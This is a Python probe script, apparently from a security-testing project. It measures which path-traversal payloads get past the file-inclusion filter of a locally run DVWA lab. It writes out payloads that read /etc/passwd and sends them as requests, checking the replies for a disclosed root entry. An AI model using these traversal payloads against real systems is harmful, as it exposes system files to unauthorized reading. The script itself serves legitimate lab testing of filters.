"""D-88 / ADR-087: measure the traversal filter-bypass matrix on DVWA fi medium.

DVWA File Inclusion ``security=medium`` applies a single, non-recursive filter
(``source/medium.php`` in the pinned image):

    $file = str_replace( array( "http://", "https://" ), "", $file );
    $file = str_replace( array( "../", "..\\"" ), "", $file );

This probe reads, against a DVWA instance you run yourself, which traversal
shapes defeat that real filter and which it blocks:

- plain ``../../../../etc/passwd``    -> blocked (one non-recursive strip leaves
  a relative path that does not escape);
- ``....//....//....//....//etc/passwd`` -> blocked on THIS sink (measured: the
  medium include never discloses it; the ``....//`` shape defeats a *recursive*
  stripper, not this non-recursive one);
- absolute ``/etc/passwd``            -> DISCLOSED (no ``../`` for the filter to
  strip; the absolute-path family ``traversal_passwd_abs`` defeats medium).

``security=impossible`` (four-name whitelist) discloses nothing (ceiling 0/0).

The recall floor (ADR-087 D3): at least one bypass family discloses at medium
where plain ``../`` does not -- met by the absolute-path family. The two new
families this ADR adds (base-dir-then-traversal, fullwidth solidus) have no
local target that implements the validator they defeat, so their recall is not
measured here (ADR-087 D3, recorded honestly).

Usage (after the README bring-up, which yields a logged-in PHPSESSID):

    python -I probe_bypass_medium.py --base http://localhost:8099 --session <PHPSESSID>

Exit 0 only when the measured dispositions hold. No third-party host: point it
only at a DVWA instance you run yourself.
"""

from __future__ import annotations

import argparse
import re
import sys
import urllib.parse
import urllib.request

FI_PATH = "/vulnerabilities/fi/"
# A disclosed /etc/passwd has the root account line; a benign page does not.
PASSWD_MARKER = re.compile(r"root:[^:\n]*:0:0:")

PLAIN = "../../../../etc/passwd"
DOUBLE = "....//....//....//....//etc/passwd"
ABSOLUTE = "/etc/passwd"


def _get(base: str, session: str, security: str, page: str) -> str:
    url = base.rstrip("/") + FI_PATH + "?" + urllib.parse.urlencode({"page": page})
    req = urllib.request.Request(url)
    req.add_header("Cookie", f"PHPSESSID={session}; security={security}")
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.read().decode("utf-8", errors="replace")


def _discloses(body: str) -> bool:
    return bool(PASSWD_MARKER.search(body))


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--base", required=True, help="DVWA base URL you run yourself")
    ap.add_argument("--session", required=True, help="logged-in PHPSESSID")
    args = ap.parse_args(argv)

    def disc(security: str, page: str) -> bool:
        return _discloses(_get(args.base, args.session, security, page))

    med_plain = disc("medium", PLAIN)
    med_double = disc("medium", DOUBLE)
    med_abs = disc("medium", ABSOLUTE)
    imp_abs = disc("impossible", ABSOLUTE)
    imp_double = disc("impossible", DOUBLE)

    print(f"medium plain ../      discloses={med_plain}   (want False)")
    print(f"medium ....//         discloses={med_double}  (want False)")
    print(f"medium /etc/passwd    discloses={med_abs}     (want True)")
    print(f"impossible /etc/passwd discloses={imp_abs}    (want False)")
    print(f"impossible ....//      discloses={imp_double}  (want False)")

    # Recall floor: an absolute read defeats medium's ../-strip where plain
    # relative traversal does not. Ceiling: impossible discloses nothing.
    ok = med_abs and not med_plain and not med_double and not imp_abs and not imp_double
    print("RESULT:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
